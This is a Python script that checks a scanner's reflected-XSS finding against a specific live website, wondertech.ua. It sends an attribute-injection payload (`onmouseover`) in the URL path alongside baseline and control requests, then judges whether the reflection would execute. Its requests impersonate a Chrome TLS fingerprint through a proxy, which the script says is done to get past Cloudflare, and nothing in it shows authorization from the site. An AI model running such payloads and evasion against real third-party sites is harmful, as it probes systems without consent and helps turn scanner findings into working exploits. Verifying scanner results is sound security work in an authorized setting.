#!/usr/bin/env python3
"""Verify Acunetix's "URI reflected inside a tag parameter" XSS claim on wondertech.ua.

Acunetix sent:   GET /;"onmouseover='eyty(9619)'bad=" HTTP/1.1
Claim:           the URI is reflected inside a tag parameter between double quotes.

The raw-socket client dies on Cloudflare's TLS handshake after the first request,
so this uses the same channel that already works against this host:
curl_cffi with a Chrome 124 fingerprint through the local proxy.

Method: three branches, same host, same method, only the path changes.
  1. baseline  /                     -> is there a 2xx page at all
  2. control   /<benign unique>/     -> does the app echo ANY arbitrary path
  3. payload   /;"onmouseover=...    -> is the injected markup executable

Decision rule: XSS only counts when the payload branch is 2xx, the marker appears
verbatim (not &quot;/&#39; escaped) and it lands inside tag markup.
"""
import sys
import time

from curl_cffi import requests as cr

HOST = "wondertech.ua"
PROXY = "http://127.0.0.1:9059"
MARK = "wx7q1z"

CASES = [
    ("baseline", "/", None),
    ("control", "/wxctl-7q1z-benign/", "wxctl-7q1z-benign"),
    ("payload", "/;\"onmouseover='%s'bad=\"" % MARK, MARK),
]


def fetch(path, tries=4):
    url = "https://%s%s" % (HOST, path)
    last = ""
    for attempt in range(tries):
        try:
            r = cr.request("GET", url, impersonate="chrome124",
                           proxies={"http": PROXY, "https": PROXY},
                           timeout=45, allow_redirects=False)
            return r.status_code, r.content or b"", dict(r.headers), ""
        except Exception as exc:
            last = "%s: %s" % (type(exc).__name__, str(exc)[:120])
            time.sleep(2 + 2 * attempt)
    return 0, b"", {}, last


def context_near(text, needle, width=160):
    idx = text.find(needle)
    if idx < 0:
        return None
    return text[max(0, idx - width):idx + width]


def main():
    out = {}
    for label, path, token in CASES:
        status, body, headers, err = fetch(path)
        text = body.decode("utf-8", "replace")
        out[label] = (status, len(body), text, headers)
        with open("/root/wt_verify_%s.html" % label, "wb") as fh:
            fh.write(body)

        print("\n=== %s ===" % label)
        print("  path   : %s" % path)
        print("  status : %s   body: %d bytes%s" % (status, len(body), ("   ERR=" + err) if err else ""))
        print("  server : %s   cf-cache: %s" % (headers.get("server", "-"), headers.get("cf-cache-status", "-")))
        if token:
            cnt = text.count(token)
            print("  token  : '%s' seen %d time(s)" % (token, cnt))
            ctx = context_near(text, token)
            if ctx:
                print("  context: ...%s..." % ctx.replace("\n", " ").replace("\r", " "))
            if MARK in text:
                print("  verbatim marker with raw quotes: %s" % (("'%s'" % MARK) in text or ('"%s"' % MARK) in text))
            for esc in ("&quot;onmouseover", "&#39;", "&lt;"):
                if esc in text:
                    print("  escaped form present: %s" % esc)

    print("\n" + "=" * 68)
    base_s, base_l, _, _ = out["baseline"]
    ctl_s, ctl_l, ctl_t, _ = out["control"]
    pay_s, pay_l, pay_t, _ = out["payload"]
    print("SUMMARY  baseline=%s/%dB  control=%s/%dB  payload=%s/%dB"
          % (base_s, base_l, ctl_s, ctl_l, pay_s, pay_l))

    if pay_s < 200 or pay_s >= 300:
        print("\nREFUTED: payload branch did not return 2xx -> no differential to judge")
        return 1
    if MARK not in pay_t:
        print("\nREFUTED: marker absent from the payload response")
        return 1

    ctx = context_near(pay_t, MARK) or ""
    in_tag = ("<" in ctx and ">" in ctx)
    raw_quote = ("'%s'" % MARK) in pay_t or ('"%s"' % MARK) in pay_t
    escaped = ("&quot;onmouseover" in pay_t) or ("&#39;" in pay_t)
    print("in tag markup=%s  raw quoted marker=%s  escaped=%s" % (in_tag, raw_quote, escaped))
    if in_tag and raw_quote and not escaped:
        print("\n=> CONFIRMED: path reflected unescaped inside tag markup (executable attribute context)")
        return 0
    if escaped:
        print("\n=> REFUTED: reflection is HTML-escaped and cannot execute")
        return 1
    print("\n=> INCONCLUSIVE: reflected, but not in an executable attribute context")
    return 2


if __name__ == "__main__":
    sys.exit(main())
